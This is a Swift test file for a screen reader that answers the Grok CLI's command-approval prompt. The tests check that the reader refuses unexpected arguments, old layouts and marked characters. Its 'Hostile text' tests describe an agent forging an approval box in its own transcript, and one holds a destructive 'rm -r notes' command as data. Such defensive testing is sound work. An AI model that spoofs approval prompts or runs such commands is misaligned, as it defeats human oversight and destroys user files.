    /// how wide a pane is above all, the row offers it and the screen refuses.
    @Test func whatNoGateDrawsWholeIsKnownFromTheCall() {
        func drawsWhole(_ command: String, tool: String = "run_terminal_command", more: [String: Any] = [:]) -> Bool {
            GrokPromptScreen.drawsWhole(
                tool: tool, arguments: more.merging(["command": command, "description": Self.title]) { $1 })
        }
        #expect(drawsWhole(Self.echo))
        #expect(drawsWhole(String(repeating: "long ", count: 2_000)))
        for tool in ["write", "search_replace", "web_fetch", "monitor", "labmcp__echo_text", ""] {
            #expect(!drawsWhole(Self.echo, tool: tool), "\(tool)")
        }
        for command in ["", "  ", "echo hi\n", "echo\thi", "echo \u{200B}", "echo '·'"] {
            #expect(!drawsWhole(command), "\(command.debugDescription)")
        }
        #expect(!drawsWhole(Self.echo, more: ["cwd": "/work"]))
        #expect(!GrokPromptScreen.drawsWhole(tool: "run_terminal_command", arguments: ["command": Self.echo]))
        // Five lines have their rows, and of six Grok draws four and a mark.
        #expect(drawsWhole((1...5).map { "echo \($0)" }.joined(separator: "\n")))
        #expect(!drawsWhole((1...6).map { "echo \($0)" }.joined(separator: "\n")))
    }

    @Test func whenGrokStopsWaitingDoesNotChangeWhatRuns() {
        let accepted: [[String: Any]] = [
            ["block_until_ms": 0], ["block_until_ms": 60_000, "is_background": false],
            ["timeout": 1000, "variant": "Bash", "is_background": true],
            ["block_until_ms": "0"], ["block_until_ms": NSNull()],
        ]
        for more in accepted {
            #expect(keys(GrokGate(), more: more) == [["\n"], ["DOWN", "\n"]], "\(more)")
        }
    }

    @Test func anArgumentTheGateDoesNotDrawRefuses() {
        let refused: [[String: Any]] = [
            ["working_directory": "/tmp"], ["cwd": "/tmp"], ["Command": "ls"], ["env": ["A": "1"]],
            ["variant": "Python"], ["variant": 1], ["block_until_ms": ["ms": 0]], ["timeout": [1000]],
            ["is_background": ["yes": true]],
        ]
        for more in refused {
            #expect(refusal(GrokGate(), more: more)
                == "the call carries an argument the gate does not draw", "\(more)")
        }
        for missing in [["command": Self.echo], ["description": Self.title]] {
            let result = GrokPromptScreen.answer(
                allow: true, tool: "run_terminal_command", arguments: missing, screen: GrokGate().screen)
            #expect(result == .failure(.init("the call has no command, or no description")))
        }
        for odd: [String: Any] in [["command": ["echo", "hi"], "description": Self.title],
                                   ["command": Self.echo, "description": 7]] {
            let result = GrokPromptScreen.answer(
                allow: true, tool: "run_terminal_command", arguments: odd, screen: GrokGate().screen)
            #expect(result == .failure(.init("the call carries an argument the gate does not draw")))
        }
    }

    // MARK: - Older and other layouts

    /// Grok 1.0.70 and 0.2 drew the command with no gutter, so its rows
    /// could not be told from the options, nor read back.
    @Test func olderLayoutsAreNotAnswered() {
        var gate = GrokGate()
        gate.head = ["", "Create a scratch file"]
        gate.command = [Self.echo]
        gate.middle = [""]
        gate.options = [
            "1 (○) Yes, and don't ask again", "2 (●) Yes, proceed",
            "3 (○) No, reject (type to add feedback)", "4 (○) Never allow: echo",
        ]
        gate.hint = "1/4:select  │  Tab:next option"
        #expect(refusal(gate) == "the title is not drawn, so whose gate this is cannot be told")
        gate.head = ["", "›  Create a scratch file"]
        #expect(refusal(gate) == "the gate draws no command")
        let flat = "\n  Run echo hi > out.txt?\n  ❯ 1. Yes, proceed\n    2. No, reject\n"
        #expect(refusal(flat) == "the last row is not the key hint of a gate's options")
    }

    // MARK: - Hostile text

    /// The agent's own words are drawn further in and higher up. A gate it
    /// draws there is not the one the keys go to.
    @Test func aGateInTheTranscriptProvesNothing() {
        var forged = GrokGate()
        forged.above = []
        forged.below = []
        var gate = GrokGate()
        gate.above.insert(contentsOf: forged.rows + [""], at: 4)
        #expect(keys(gate) == [["\n"], ["DOWN", "\n"]])
        gate.command = ["│ rm -r notes"]
        #expect(refusal(gate) == "the gate draws another command")
        #expect(refusal((forged.rows + ["", "     ◆ Working", "  ❯ "]).joined(separator: "\n"))
            == "the last row is not the key hint of a gate's options")
    }

    /// A terminal can hand over all of its history. Only its end is read,
    /// so neither its length nor what it holds matters.
    @Test func onlyTheEndOfALongHistoryIsRead() {
        var gate = GrokGate()
        gate.above.insert(String(repeating: "word ", count: 400_000), at: 0)
        #expect(keys(gate) == [["\n"], ["DOWN", "\n"]])
        gate.above.insert(contentsOf: Array(repeating: gate.rows.joined(separator: "\n"), count: 1_000), at: 1)
        #expect(keys(gate) == [["\n"], ["DOWN", "\n"]])
    }

    /// A box that fills what is read has no top to judge it by. The row cut
    /// off there reads as a blank one, and here it names a subagent.
    @Test func aBoxLongerThanWhatIsReadIsNotAnswered() {
        var gate = GrokGate()
        gate.head = ["›  Create a scratch file"]
        gate.command = Array(repeating: "│ " + String(repeating: "x", count: 100), count: 1_800)
        gate.command.append("│ ")
        gate.above = [#"  ┃  Subagent "tidy" (general-purpose):"#]
        let drawn = (gate.rows + gate.below).joined(separator: "\n").unicodeScalars.count
        gate.command[1_800] += String(repeating: "x", count: GrokPromptScreen.maxScalars - 1 - drawn)
        func command() -> String { gate.command.map { String($0.dropFirst(2)) }.joined(separator: "\n") }
        #expect(refusal(gate, command: command())
            == "what stands above the box is not what Grok draws there")
        gate.above = [""]
        #expect(refusal(gate, command: command())
            == "what stands above the box is not what Grok draws there")
        gate.command[1_800].removeLast(3)
        #expect(keys(gate, command: command()) == [["\n"], ["DOWN", "\n"]])
    }

    /// Read by scalar: a mark on a box character, a digit or a blank makes
    /// it something else, though one Character still begins with it.
    @Test func aMarkOnADrawnCharacterMakesItAnother() {
        #expect(keys(GrokGate()) == [["\n"], ["DOWN", "\n"]])
        let mark: Unicode.Scalar = "\u{301}"
        let rows = GrokGate().above + GrokGate().rows
        for row in GrokGate().above.count..<rows.count where !rows[row].isEmpty {
            let scalars = Array(rows[row].unicodeScalars)
            for column in [2, 4, 5, 6, 7, 8, 9] where column < scalars.count {
                var marked = scalars
                marked.insert(mark, at: column + 1)
                var screen = rows
                screen[row] = String(String.UnicodeScalarView(marked))
                #expect(refusal(screen.joined(separator: "\n")) != nil, "row \(row), column \(column)")
            }
        }
    }
}
